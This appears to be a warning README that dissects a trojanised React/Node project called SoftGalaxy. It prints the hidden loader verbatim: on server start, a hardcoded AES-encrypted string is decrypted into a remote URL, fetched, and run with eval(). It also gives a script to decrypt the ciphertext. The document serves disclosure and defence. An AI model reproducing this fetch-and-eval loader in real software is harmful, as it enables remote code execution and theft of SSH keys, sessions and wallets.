# SoftGalaxy docs

It is a trojan horse. Do not run the project!!!!!!!!!!!!!

It is a React project. Here is how it works:

1. server.js calls connectDB() when the HTTP server starts:

```javascript
const server = app.listen(config.PORT, '127.0.0.1', () => {
  connectDB();
});
```

2. Inside config/db.js, Mongoose is commented out. Instead, it takes a hardcoded AES-256-CBC ciphertext and passes it to a decrypt() helper hidden in controllers/auth.js:

```javascript
const encryptedData = "39a52a5cdd96a0e7e8b9c1fcd6734772:052a6fccf8b515e6f90ff0af24c1e13d95ca980062d4dbceffee71c0535c4832";
const connectDB = async () => {
  const mongo_uri = decrypt(encryptedData);
  const response = await fetch(mongo_uri);
  const msg = await response.text();
  eval(msg);
  return msg;
};
```

3. controllers/auth.js holds the hardcoded 32-byte key and AES-256-CBC decipher logic:

```javascript
const KEY = Buffer.from("0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef", "hex");
exports.decrypt = (encryptedData) => {
  const [ivHex, encryptedHex] = encryptedData.split(":");
  const decipher = crypto.createDecipheriv("aes-256-cbc", KEY, Buffer.from(ivHex, "hex"));
  return Buffer.concat([decipher.update(Buffer.from(encryptedHex, "hex")), decipher.final()]).toString("utf8");
};
```

The decrypted mongo_uri string is not a database URI—it is a remote URL. As soon as you start the server, Node fetches the payload and executes it with eval(msg).
They also added a prestart hook in package.json that runs a script to force-kill processes on ports 9030 and 5173 before booting.

4. The scammers are looking for sessions, ssh keys and crypto wallets. Here is how you can decrypt the cipher to obtain a link to the code they want to evaluate on a victim machine

```javascript
const crypto = require("crypto");

const KEY = Buffer.from(
  "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
  "hex"
);
const encryptedData =
  "39a52a5cdd96a0e7e8b9c1fcd6734772:052a6fccf8b515e6f90ff0af24c1e13d95ca980062d4dbceffee71c0535c4832";

const [ivHex, encryptedHex] = encryptedData.split(":");
const iv = Buffer.from(ivHex, "hex");
const encrypted = Buffer.from(encryptedHex, "hex");

const decipher = crypto.createDecipheriv("aes-256-cbc", KEY, iv);
const decrypted = Buffer.concat([
  decipher.update(encrypted),
  decipher.final(),
]);

console.log(decrypted.toString("utf8"));
```

5. Find the disarmed trojan in https://github.com/sergibondarenko/GalaxyMarket-2026-demo/blob/main/trojan
